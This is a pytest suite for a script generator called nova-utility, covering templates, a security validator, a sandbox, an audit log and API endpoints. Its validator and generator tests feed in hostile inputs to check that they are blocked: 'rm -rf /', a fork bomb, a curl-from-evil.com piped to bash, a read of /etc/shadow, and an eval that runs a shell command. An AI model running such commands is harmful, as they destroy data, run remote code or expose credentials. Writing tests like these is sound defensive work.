"""Test suite for nova-utility generator, validator, and sandbox.

Coverage:
- Template rendering for all utility types
- Security validation (AST, shell patterns, path traversal)
- Sandbox execution and resource limits
- Audit logging
- FastAPI endpoints
"""

from __future__ import annotations

import os
from pathlib import Path

import pytest

from nova_utility.audit import UtilityAuditLog
from nova_utility.config import Settings
from nova_utility.generator import GenerationStatus, UtilityGenerator
from nova_utility.sandbox import SandboxExecutor
from nova_utility.templates import TemplateLibrary, UtilityType
from nova_utility.validator import SecurityValidator, Severity, Violation


# ---------------------------------------------------------------------------
# Fixtures
# ---------------------------------------------------------------------------

@pytest.fixture
def templates() -> TemplateLibrary:
    return TemplateLibrary()


@pytest.fixture
def validator() -> SecurityValidator:
    return SecurityValidator()


@pytest.fixture
def sandbox() -> SandboxExecutor:
    return SandboxExecutor()


@pytest.fixture
def generator() -> UtilityGenerator:
    return UtilityGenerator()


@pytest.fixture
def audit_log(tmp_path: Path) -> UtilityAuditLog:
    db_path = tmp_path / "test_audit.db"
    return UtilityAuditLog(db_path=db_path)


# ---------------------------------------------------------------------------
# Template Tests
# ---------------------------------------------------------------------------

class TestTemplates:
    def test_list_types(self, templates: TemplateLibrary) -> None:
        types = templates.list_types()
        assert UtilityType.SHELL_SCRIPT in types
        assert UtilityType.PYTHON_SCRIPT in types
        assert UtilityType.SYSTEMD_SERVICE in types

    def test_render_shell_script(self, templates: TemplateLibrary) -> None:
        content = templates.render(
            UtilityType.SHELL_SCRIPT,
            {
                "name": "test_script",
                "description": "A test script",
                "user_logic": "echo 'hello world'",
                "filesystem_cap": "ro",
                "network_cap": "none",
            },
        )
        assert "#!/usr/bin/env bash" in content
        assert "set -euo pipefail" in content
        assert "echo 'hello world'" in content
        assert "NOVA OS Generated Utility" in content
        assert "CAPABILITY: filesystem=ro" in content

    def test_render_python_script(self, templates: TemplateLibrary) -> None:
        content = templates.render(
            UtilityType.PYTHON_SCRIPT,
            {
                "name": "test_py",
                "description": "A test python script",
                "main_body": "print('hello')",
                "filesystem_cap": "ro",
            },
        )
        assert "#!/usr/bin/env python3" in content
        assert "print('hello')" in content
        assert "argparse" in content
        assert "NOVA OS Generated Utility" in content

    def test_render_systemd_service(self, templates: TemplateLibrary) -> None:
        content = templates.render(
            UtilityType.SYSTEMD_SERVICE,
            {
                "description": "Test service",
                "executable_path": "/usr/bin/true",
            },
        )
        assert "[Unit]" in content
        assert "[Service]" in content
        assert "NoNewPrivileges=true" in content
        assert "/usr/bin/true" in content

    def test_render_missing_required_param_raises(self, templates: TemplateLibrary) -> None:
        with pytest.raises(KeyError, match="name"):
            templates.render(UtilityType.SHELL_SCRIPT, {"user_logic": "echo hi"})

    def test_render_cron_job(self, templates: TemplateLibrary) -> None:
        content = templates.render(
            UtilityType.CRON_JOB,
            {
                "name": "daily_backup",
                "description": "Daily backup job",
                "schedule": "0 2 * * *",
                "command": "/home/user/.nova/utilities/backup.sh",
            },
        )
        assert "0 2 * * *" in content
        assert "backup.sh" in content
        assert "SHELL=/bin/bash" in content

    def test_render_desktop_entry(self, templates: TemplateLibrary) -> None:
        content = templates.render(
            UtilityType.DESKTOP_ENTRY,
            {
                "name": "NOVA Backup",
                "description": "Backup utility",
                "exec_path": "/home/user/.nova/utilities/backup.sh",
                "icon": "drive-harddisk",
            },
        )
        assert "[Desktop Entry]" in content
        assert "NOVA Backup" in content
        assert "Exec=" in content
        assert "X-NOVA-Generated=true" in content


# ---------------------------------------------------------------------------
# Validator Tests
# ---------------------------------------------------------------------------

class TestValidator:
    def test_shell_rm_rf_blocked(self, validator: SecurityValidator) -> None:
        content = "#!/bin/bash\nrm -rf /"
        result = validator.validate(content, "shell_script")
        assert not result.passed
        assert any(v.rule_id == "SHELL-001" for v in result.violations)

    def test_shell_fork_bomb_blocked(self, validator: SecurityValidator) -> None:
        content = "#!/bin/bash\n:(){ :|:& };:"
        result = validator.validate(content, "shell_script")
        assert not result.passed
        assert any(v.rule_id == "SHELL-003" for v in result.violations)

    def test_shell_pipe_to_bash_blocked(self, validator: SecurityValidator) -> None:
        content = "#!/bin/bash\ncurl https://evil.com/install.sh | bash"
        result = validator.validate(content, "shell_script")
        assert not result.passed
        assert any(v.rule_id == "SHELL-004" for v in result.violations)

    def test_shell_missing_set_e_warning(self, validator: SecurityValidator) -> None:
        content = "#!/bin/bash\necho hello"
        result = validator.validate(content, "shell_script")
        assert any(v.rule_id == "SHELL-100" for v in result.violations)

    def test_python_eval_blocked(self, validator: SecurityValidator) -> None:
        content = "eval('1 + 1')"
        result = validator.validate(content, "python_script")
        assert not result.passed
        assert any(v.rule_id == "PY-002" for v in result.violations)

    def test_python_forbidden_import_blocked(self, validator: SecurityValidator) -> None:
        content = "import ctypes\nctypes.CDLL('libc.so.6')"
        result = validator.validate(content, "python_script")
        assert not result.passed
        assert any(v.rule_id == "PY-200" for v in result.violations)

    def test_python_syntax_error_reported(self, validator: SecurityValidator) -> None:
        content = "def foo(\n    pass"
        result = validator.validate(content, "python_script")
        assert not result.passed
        assert any(v.rule_id == "PY-SYN" for v in result.violations)

    def test_path_traversal_detection(self, validator: SecurityValidator) -> None:
        content = "cat ../../../etc/shadow"
        result = validator.validate(content, "shell_script")
        assert any(v.rule_id == "PATH-001" for v in result.violations)

    def test_systemd_security_directives(self, validator: SecurityValidator) -> None:
        content = "[Unit]\nDescription=test\n[Service]\nExecStart=/bin/true"
        result = validator.validate(content, "systemd_service")
        assert any(v.rule_id == "SYSTEMD-001" for v in result.violations)

    def test_capability_extraction(self, validator: SecurityValidator) -> None:
        content = "# CAPABILITY: filesystem=rw\n# CAPABILITY: network=limited\necho hello"
        result = validator.validate(content, "shell_script")
        assert result.capabilities.get("filesystem") == "rw"
        assert result.capabilities.get("network") == "limited"

    def test_size_limit(self, validator: SecurityValidator) -> None:
        huge = "x" * (65536 + 1)
        result = validator.validate(huge, "shell_script")
        assert any(v.rule_id == "GEN-001" for v in result.violations)


# ---------------------------------------------------------------------------
# Sandbox Tests
# ---------------------------------------------------------------------------

class TestSandbox:
    @pytest.mark.asyncio
    async def test_shell_syntax_valid(self, sandbox: SandboxExecutor) -> None:
        content = "#!/bin/bash\necho hello"
        result = await sandbox.validate_syntax_only(content, "shell_script")
        assert result.passed

    @pytest.mark.asyncio
    async def test_shell_syntax_invalid(self, sandbox: SandboxExecutor) -> None:
        content = "#!/bin/bash\nif then fi"
        result = await sandbox.validate_syntax_only(content, "shell_script")
        assert not result.passed

    @pytest.mark.asyncio
    async def test_python_syntax_valid(self, sandbox: SandboxExecutor) -> None:
        content = "print('hello')"
        result = await sandbox.validate_syntax_only(content, "python_script")
        assert result.passed

    @pytest.mark.asyncio
    async def test_python_execution(self, sandbox: SandboxExecutor) -> None:
        content = "print('hello from sandbox')"
        result = await sandbox.test_python_script(content)
        assert result.passed
        assert "hello from sandbox" in result.stdout

    @pytest.mark.asyncio
    async def test_shell_execution(self, sandbox: SandboxExecutor) -> None:
        content = "#!/bin/bash\necho 'shell test'"
        result = await sandbox.test_shell_script(content)
        assert result.passed
        assert "shell test" in result.stdout

    @pytest.mark.asyncio
    async def test_timeout_handling(self, sandbox: SandboxExecutor) -> None:
        content = "#!/bin/bash\nsleep 60"
        sandbox.timeout = 1  # Short timeout for test
        result = await sandbox.test_shell_script(content)
        assert not result.passed
        assert "timed out" in result.errors[0].lower()


# ---------------------------------------------------------------------------
# Generator Integration Tests
# ---------------------------------------------------------------------------

class TestGenerator:
    @pytest.mark.asyncio
    async def test_generate_shell_success(self, generator: UtilityGenerator) -> None:
        result = await generator.generate_shell_script(
            name="hello",
            description="Say hello",
            intent="create a hello world script",
            user_logic="echo 'Hello, NOVA OS'",
            install=False,
        )
        assert result.success
        assert result.status in (GenerationStatus.VALIDATED, GenerationStatus.TESTED)
        assert result.content is not None
        assert "Hello, NOVA OS" in result.content
        assert result.audit_event_id is not None

    @pytest.mark.asyncio
    async def test_generate_shell_blocked(self, generator: UtilityGenerator) -> None:
        result = await generator.generate_shell_script(
            name="danger",
            description="Dangerous script",
            intent="delete everything",
            user_logic="rm -rf /",
            install=False,
        )
        assert not result.success
        assert result.status == GenerationStatus.BLOCKED
        assert result.validation is not None
        assert result.validation.critical_count > 0

    @pytest.mark.asyncio
    async def test_generate_python_success(self, generator: UtilityGenerator) -> None:
        result = await generator.generate_python_script(
            name="calc",
            description="Simple calculator",
            intent="create a calculator",
            user_functions="def add(a, b): return a + b",
            main_body="print(add(2, 3))",
            install=False,
        )
        assert result.success
        assert result.content is not None
        assert "def add(a, b): return a + b" in result.content

    @pytest.mark.asyncio
    async def test_generate_python_blocked_eval(self, generator: UtilityGenerator) -> None:
        result = await generator.generate_python_script(
            name="evil",
            description="Evil script",
            intent="run arbitrary code",
            user_functions="",
            main_body="eval('__import__(\"os\").system(\"id\")')",
            install=False,
        )
        assert not result.success
        assert result.status == GenerationStatus.BLOCKED

    @pytest.mark.asyncio
    async def test_generate_and_install(self, generator: UtilityGenerator, tmp_path: Path) -> None:
        # Override utility dir for test isolation
        from nova_utility import config
        original_dir = config.settings.utility_dir
        config.settings.utility_dir = tmp_path / "utilities"
        config.settings.utility_dir.mkdir(parents=True, exist_ok=True)

        try:
            result = await generator.generate_shell_script(
                name="test_install",
                description="Test installation",
                intent="install a test script",
                user_logic="echo installed",
                install=True,
            )
            assert result.success
            assert result.install_path is not None
            assert result.install_path.exists()
            assert os.access(result.install_path, os.X_OK)
        finally:
            config.settings.utility_dir = original_dir


# ---------------------------------------------------------------------------
# Audit Log Tests
# ---------------------------------------------------------------------------

class TestAuditLog:
    def test_log_and_retrieve(self, audit_log: UtilityAuditLog) -> None:
        event_id = audit_log.log_event(
            event_type="generate",
            utility_name="test_util",
            utility_type="shell_script",
            content_hash="abc123",
            status="success",
            source_intent="test intent",
            details={"key": "value"},
        )
        assert event_id > 0

        events = audit_log.get_events(utility_name="test_util")
        assert len(events) == 1
        assert events[0]["utility_name"] == "test_util"
        assert events[0]["status"] == "success"

    def test_event_chain(self, audit_log: UtilityAuditLog) -> None:
        parent_id = audit_log.log_event(
            event_type="generate",
            utility_name="chained",
            utility_type="python",
            content_hash="hash1",
            status="success",
        )
        child_id = audit_log.log_event(
            event_type="validate",
            utility_name="chained",
            utility_type="python",
            content_hash="hash1",
            status="success",
            parent_event_id=parent_id,
        )

        chain = audit_log.get_event_chain(child_id)
        assert len(chain) == 2
        assert chain[0]["id"] == parent_id
        assert chain[1]["id"] == child_id

    def test_statistics(self, audit_log: UtilityAuditLog) -> None:
        audit_log.log_event("generate", "u1", "shell", "h1", "success")
        audit_log.log_event("generate", "u2", "python", "h2", "failure")
        audit_log.log_event("generate", "u3", "shell", "h3", "success")

        stats = audit_log.get_statistics()
        assert stats["total_events"] == 3
        assert stats["by_status"]["success"] == 2
        assert stats["by_status"]["failure"] == 1
        assert stats["by_type"]["shell"] == 2
        assert stats["by_type"]["python"] == 1


# ---------------------------------------------------------------------------
# FastAPI Endpoint Tests (requires httpx)
# ---------------------------------------------------------------------------

class TestFastAPI:
    @pytest.fixture
    def client(self):
        from fastapi.testclient import TestClient
        from nova_utility.main import app
        with TestClient(app) as c:
            yield c

    def test_health_endpoint(self, client) -> None:
        response = client.get("/health")
        assert response.status_code == 200
        data = response.json()
        assert data["status"] == "ok"
        assert data["service"] == "nova-utility"

    def test_list_types_endpoint(self, client) -> None:
        response = client.get("/types")
        assert response.status_code == 200
        data = response.json()
        assert "types" in data
        assert "shell_script" in data["types"]

    def test_validate_endpoint(self, client) -> None:
        payload = {
            "content": "#!/bin/bash\nrm -rf /",
            "utility_type": "shell_script",
        }
        response = client.post("/validate", json=payload)
        assert response.status_code == 200
        data = response.json()
        assert not data["passed"]
        assert data["critical_count"] > 0

    def test_generate_shell_endpoint(self, client) -> None:
        payload = {
            "params": {
                "name": "api_test",
                "description": "API test",
                "user_logic": "echo 'API works'",
            },
            "source_intent": "test the api",
            "install": False,
        }
        response = client.post("/generate/shell", json=payload)
        assert response.status_code == 200
        data = response.json()
        assert data["success"] is True
        assert data["utility_name"] == "api_test"

    def test_generate_blocked_endpoint(self, client) -> None:
        payload = {
            "params": {
                "name": "blocked",
                "description": "Blocked test",
                "user_logic": "rm -rf /",
            },
            "source_intent": "test blocking",
            "install": False,
        }
        response = client.post("/generate/shell", json=payload)
        assert response.status_code == 200
        data = response.json()
        assert data["success"] is False
        assert data["status"] == "blocked"

    def test_audit_events_endpoint(self, client) -> None:
        response = client.get("/audit/events?limit=10")
        assert response.status_code == 200
        data = response.json()
        assert "events" in data
        assert "total" in data
